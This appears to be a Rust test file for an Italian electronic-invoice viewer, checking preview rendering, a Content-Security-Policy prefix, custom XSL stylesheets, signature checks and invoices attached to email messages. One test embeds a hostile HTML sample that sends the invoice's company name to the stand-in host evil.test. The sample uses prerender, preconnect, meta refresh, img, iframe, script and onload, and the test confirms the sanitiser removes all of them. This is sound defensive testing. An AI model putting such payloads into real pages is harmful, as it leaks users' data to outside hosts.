mod common;

use std::fs;
use std::path::Path;
use std::sync::Arc;
use std::thread;
use std::time::Duration;

use invoice_app::backend::{AppError, Filter, InvoiceId, ViewRef};
use invoice_core::{View, render};
use serde_json::json;

use common::{App, FIXTURES, Lab, code, copy_fixture, write_message};

const OWN_VIEWS: [ViewRef; 2] = [ViewRef::Semplificata, ViewRef::Completa];

/// What the preview adds to each page, before anything else.
const POLICY: &str = "<meta http-equiv=\"Content-Security-Policy\" content=\"default-src 'none'; \
     style-src 'unsafe-inline'; img-src data:; form-action 'none'; base-uri 'none'\">\
     <base target=\"_blank\">";

/// The stylesheet with this template for the whole invoice.
fn stylesheet(template: &str) -> String {
    format!(
        r#"<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
        <xsl:output method="html"/><xsl:template match="/">{template}</xsl:template></xsl:stylesheet>"#
    )
}

/// The fixtures, scanned.
fn open(lab: &Lab) -> App {
    let app = lab.app();
    app.open(&lab.root());
    app.wait_finished();
    app
}

fn id(app: &App, file_name: &str) -> InvoiceId {
    let id = app.row(file_name).id;
    InvoiceId { body: 0, ..id }
}

/// Renders the ordinary invoice with a stylesheet made of this template.
fn render_with(template: &str) -> Result<String, AppError> {
    let lab = Lab::with_fixtures();
    let xsl = stylesheet(template);
    let id_of_sheet = lab
        .store()
        .add_stylesheet("p.xsl", xsl.as_bytes())
        .unwrap()
        .id;
    let app = open(&lab);
    let id = id(&app, "ordinaria.xml");
    app.backend
        .render_invoice(&id, &ViewRef::Custom { id: id_of_sheet })
}

#[test]
fn le_viste_mostrano_la_fattura() {
    let lab = Lab::with_fixtures();
    let app = open(&lab);
    for view in OWN_VIEWS {
        for (file, body, number) in [
            ("ordinaria.xml", 0, "42/A"),
            ("ordinaria.xml.p7m", 0, "42/A"),
            ("lotto.xml", 1, "2"),
            ("semplificata.xml", 0, "7"),
        ] {
            let id = InvoiceId {
                body,
                ..id(&app, file)
            };
            let html = app.backend.render_invoice(&id, &view).unwrap();
            assert!(html.contains("ALFA SRL"), "{file} {view:?}");
            let shown = format!("N. <strong>{number}</strong>");
            assert_eq!(html.matches("N. <strong>").count(), 1, "{file} {view:?}");
            assert!(html.contains(&shown), "{file} {view:?}");
        }
    }
}

/// The page of the engine is not altered but for what is added at its start.
#[test]
fn la_pagina_ha_la_sua_politica_di_sicurezza() {
    let lab = Lab::with_fixtures();
    let app = open(&lab);
    let xml = fs::read(Path::new(FIXTURES).join("ordinaria.xml")).unwrap();
    for (view, own) in OWN_VIEWS
        .into_iter()
        .zip([View::Semplificata, View::Completa])
    {
        let html = app
            .backend
            .render_invoice(&id(&app, "ordinaria.xml"), &view);
        let expected = render(&xml, Some(0), &own).unwrap();
        assert_eq!(html.unwrap(), format!("{POLICY}{expected}"));
    }
}

#[test]
fn un_foglio_importato_e_la_sua_rimozione() {
    let lab = Lab::with_fixtures();
    let template = r#"<p>MIO <xsl:value-of select="//Numero"/></p>"#;
    let store = lab.store();
    let sheet = store
        .add_stylesheet("Mio.xsl", stylesheet(template).as_bytes())
        .unwrap();
    let app = open(&lab);
    assert_eq!(
        json!(app.backend.stylesheets().unwrap()),
        json!([{ "id": sheet.id, "name": "Mio" }])
    );

    let id = id(&app, "ordinaria.xml");
    let view: ViewRef =
        serde_json::from_value(json!({ "kind": "custom", "id": sheet.id })).unwrap();
    let html = app.backend.render_invoice(&id, &view).unwrap();
    assert!(html.contains("<p>MIO 42/A</p>"), "{html}");

    store.remove_stylesheet(sheet.id).unwrap();
    assert_eq!(
        code(app.backend.render_invoice(&id, &view)),
        "foglio_assente"
    );
    assert_eq!(json!(app.backend.stylesheets().unwrap()), json!([]));
    assert!(app.backend.render_invoice(&id, &ViewRef::Completa).is_ok());
}

/// The engine cleans it: what is left asks nothing of the network.
#[test]
fn un_foglio_ostile_perde_cio_che_agisce() {
    let page = r#"<html><head><script>document.title='X'</script>
        <link rel="prerender" href="http://evil.test/{//Denominazione}"/>
        <link rel="preconnect" href="http://evil.test/"/>
        <link rel="dns-prefetch" href="http://evil.test/"/>
        <meta http-equiv="refresh" content="0;url=http://evil.test/"/></head>
        <body onload="x()"><img src="http://evil.test/x"/><a href="http://evil.test/">qui</a>
        <iframe srcdoc="&lt;link rel='preconnect' href='http://evil.test/'>"></iframe>
        <h1>Fattura <xsl:value-of select="//Numero"/></h1></body></html>"#;
    let html = render_with(page).unwrap();
    let rest = html.strip_prefix("<!DOCTYPE html>").unwrap();
    let rest = rest.strip_prefix(POLICY).unwrap();
    assert!(rest.contains("<h1>Fattura 42/A</h1>"), "{html}");
    assert!(rest.contains("<a>qui</a>"), "{html}");
    for gone in [
        "evil.test",
        "<script",
        "<link",
        "refresh",
        "onload",
        "<iframe",
    ] {
        assert!(!rest.contains(gone), "{gone}: {html}");
    }

    let error = render_with("<script>x()</script>").unwrap_err();
    assert_eq!(error.code, "trasformazione");
}

/// Before it, the meta element would put the page in quirks mode.
#[test]
fn la_politica_segue_la_dichiarazione_del_tipo() {
    let lab = Lab::with_fixtures();
    let xsl = stylesheet("<html><body>x</body></html>").replace(
        "method=\"html\"",
        "method=\"html\" doctype-public=\"-//W3C//DTD HTML 4.01//EN\" doctype-system=\"http://www.w3.org/TR/html4/strict.dtd\"",
    );
    let sheet = lab.store().add_stylesheet("p.xsl", xsl.as_bytes()).unwrap();
    let app = open(&lab);
    let view = ViewRef::Custom { id: sheet.id };
    let html = app
        .backend
        .render_invoice(&id(&app, "ordinaria.xml"), &view)
        .unwrap();
    let (doctype, rest) = html.split_once('>').unwrap();
    assert!(
        doctype.to_lowercase().starts_with("<!doctype html"),
        "{html}"
    );
    assert!(rest.starts_with(POLICY), "{html}");
}

#[test]
fn errori_dell_anteprima() {
    let lab = Lab::with_fixtures();
    let app = open(&lab);
    let batch = id(&app, "lotto.xml");
    let outside = InvoiceId {
        body: 3,
        ..batch.clone()
    };
    let error = app
        .backend
        .render_invoice(&outside, &ViewRef::Completa)
        .unwrap_err();
    assert_eq!(error.code, "fattura");
    assert!(error.message.ends_with('.'), "{}", error.message);

    // Deleted after the scan.
    fs::remove_file(lab.root().join("2026/lotto.xml")).unwrap();
    for view in OWN_VIEWS {
        assert_eq!(
            code(app.backend.render_invoice(&batch, &view)),
            "file_assente"
        );
    }
    assert_eq!(code(app.backend.signatures(&batch.hash)), "file_assente");
    assert_eq!(app.list(Filter::default()).total, 6);

    // The stylesheet stops with a text of the invoice: it is not repeated.
    let stops =
        r#"<xsl:message terminate="yes"><xsl:value-of select="//Denominazione"/></xsl:message>"#;
    let error = render_with(stops).unwrap_err();
    assert_eq!(error.code, "trasformazione");
    assert!(!error.message.contains("ALFA"), "{}", error.message);
}

/// The keys are those of `Signatures` in `ui/src/lib/types.ts`.
#[test]
fn dati_di_firma() {
    let lab = Lab::with_fixtures();
    copy_fixture("ordinaria_xades.xml", &lab.root().join("xades.xml"));
    copy_fixture(
        "ordinaria_manomessa.xml.p7m",
        &lab.root().join("manomessa.xml.p7m"),
    );
    let app = open(&lab);
    let signatures = |file: &str| json!(app.backend.signatures(&id(&app, file).hash).unwrap());

    let signed = signatures("ordinaria.xml.p7m");
    let signature = &signed["signatures"][0];
    assert_eq!(signed["signatures"].as_array().unwrap().len(), 1);
    assert_eq!(signature["result"], "valida");
    assert_eq!(signature["kind"], "CAdES");
    assert_eq!(signature["subject"], "CN=Test Firmatario, O=Test, C=IT");
    assert!(signature["issuer"].as_str().unwrap().starts_with("CN="));
    let time = signature["signingTime"].as_str().unwrap();
    assert!(time.len() == 20 && time.ends_with('Z'), "{time}");
    assert!(signature.get("reason").is_none());
    let notes = signed["notes"].as_array().unwrap();
    assert_eq!(notes.len(), 2);
    assert!(
        notes[0]
            .as_str()
            .unwrap()
            .contains("La catena di certificati")
    );
    assert!(
        notes[1]
            .as_str()
            .unwrap()
            .contains("il nome del firmatario")
    );

    assert_eq!(
        signatures("manomessa.xml.p7m")["signatures"][0]["result"],
        "non valida"
    );

    // The list says that it is signed: the interface offers the panel.
    assert!(app.row("xades.xml").signed);
    let embedded = &signatures("xades.xml")["signatures"][0];
    assert_eq!(embedded["kind"], "XAdES");
    assert_eq!(embedded["result"], "non verificata");
    assert!(!embedded["reason"].as_str().unwrap().is_empty());

    assert!(!app.row("ordinaria.xml").signed);
    let none = json!({ "signatures": [], "timestamps": [], "notes": [] });
    assert_eq!(signatures("ordinaria.xml"), none);
}

/// The interface shows only the last page asked for, in whatever order the
/// requests arrive.
#[test]
fn un_anteprima_superata_non_si_fa() {
    let lab = Lab::with_fixtures();
    let app = open(&lab);
    let id = id(&app, "ordinaria.xml");
    let view = ViewRef::Semplificata;
    assert!(app.backend.preview(2, &id, &view).is_ok());
    let error = app.backend.preview(1, &id, &view).unwrap_err();
    assert_eq!(error.message, "La pagina richiesta non serve più.");
    assert!(app.backend.preview(3, &id, &view).is_ok());
}

/// A page that takes long must not stop the rest of the application.
#[test]
fn durante_una_trasformazione_lenta_il_resto_risponde() {
    let lab = Lab::with_fixtures();
    // Never ends: the engine gives up after 20 seconds.
    let each = r#"<xsl:for-each select="//*">"#;
    let endless = format!("{}x{}", each.repeat(12), "</xsl:for-each>".repeat(12));
    let store = lab.store();
    let sheet = store
        .add_stylesheet("lento.xsl", stylesheet(&endless).as_bytes())
        .unwrap();
    let App {
        backend,
        gate,
        events,
    } = open(&lab);
    drop((gate, events));
    let backend = Arc::new(backend);
    let rows = backend.list_invoices(Filter::default(), 0, 1).unwrap().rows;
    let id = rows[0].id.clone();

    let rendering = thread::spawn({
        let (backend, id) = (backend.clone(), id.clone());
        move || {
            backend
                .render_invoice(&id, &ViewRef::Custom { id: sheet.id })
                .is_ok()
        }
    });
    thread::sleep(Duration::from_millis(300));
    assert_eq!(
        backend
            .list_invoices(Filter::default(), 0, 50)
            .unwrap()
            .total,
        6
    );
    backend.set_flag(&id.hash, true).unwrap();
    backend.set_setting("zoom", "120").unwrap();
    assert!(backend.library_state().folder.is_some());
    assert!(backend.render_invoice(&id, &ViewRef::Semplificata).is_ok());
    // Not waited for: the process ends without it.
    assert!(!rendering.is_finished());
}

/// Whatever is done with an invoice is done with the file attached to the message.
#[test]
fn sorgente_da_messaggio() {
    let files = [
        ("ordinaria.xml", "una.xml"),
        ("ordinaria.xml.p7m", "firmata.xml.p7m"),
        ("allegati.xml", "allegati.xml"),
    ];
    let loose = Lab::empty();
    for (fixture, name) in files {
        copy_fixture(fixture, &loose.root().join(name));
    }
    let inside = Lab::empty();
    write_message(&inside.root().join("a.eml"), &files);
    let (loose_app, inside_app) = (open(&loose), open(&inside));

    for (_, name) in files {
        let id = id(&inside_app, name);
        assert_eq!(id, self::id(&loose_app, name));
        let [one, other] = [&loose_app, &inside_app].map(|app| {
            let page = app.backend.render_invoice(&id, &OWN_VIEWS[0]).unwrap();
            let signatures = json!(app.backend.signatures(&id.hash).unwrap());
            let attachments = json!(app.backend.attachments(&id).unwrap());
            (page, signatures, attachments)
        });
        assert_eq!(one, other, "{name}");
    }
    let signed = id(&inside_app, "firmata.xml.p7m");
    let signatures = inside_app.backend.signatures(&signed.hash).unwrap();
    assert_eq!(signatures.signatures.len(), 1);

    let target = inside.temp.path().join("esportata.html");
    let path = target.to_str().unwrap();
    let exported = inside_app.backend.export_html(&signed, &OWN_VIEWS[0], path);
    exported.unwrap();
    assert!(fs::read_to_string(&target).unwrap().contains("ALFA SRL"));

    let id = id(&inside_app, "allegati.xml");
    let saved = [&loose_app, &inside_app].map(|app| {
        let folder = tempfile::tempdir().unwrap();
        let path = folder.path().to_str().unwrap();
        let report = app.backend.export_attachments(&id, None, path).unwrap();
        let files = report.written.iter().map(|path| {
            let name = Path::new(path).file_name().unwrap().to_owned();
            (name, fs::read(path).unwrap())
        });
        files.collect::<Vec<_>>()
    });
    assert!(!saved[0].is_empty());
    assert_eq!(saved[0], saved[1]);
}

#[test]
fn messaggio_cambiato_dopo_la_scansione() {
    let lab = Lab::empty();
    let message = lab.root().join("a.eml");
    write_message(&message, &[("ordinaria.xml", "una.xml")]);
    copy_fixture("lotto.xml", &lab.root().join("lotto.xml"));
    let app = open(&lab);
    let (lost, other) = (id(&app, "una.xml"), id(&app, "lotto.xml"));
    let show = |id: &InvoiceId| app.backend.render_invoice(id, &OWN_VIEWS[0]);
    show(&lost).unwrap();

    write_message(&message, &[("semplificata.xml", "una.xml")]);
    assert_eq!(code(show(&lost)), "file_assente");
    fs::write(&message, "non e un messaggio").unwrap();
    assert_eq!(code(show(&lost)), "file_assente");
    assert_eq!(code(app.backend.signatures(&lost.hash)), "file_assente");
    // The rest works as before.
    show(&other).unwrap();
    app.backend.start_scan().unwrap();
    app.wait_finished();
    assert_eq!(app.list(Filter::default()).total, 3);
}
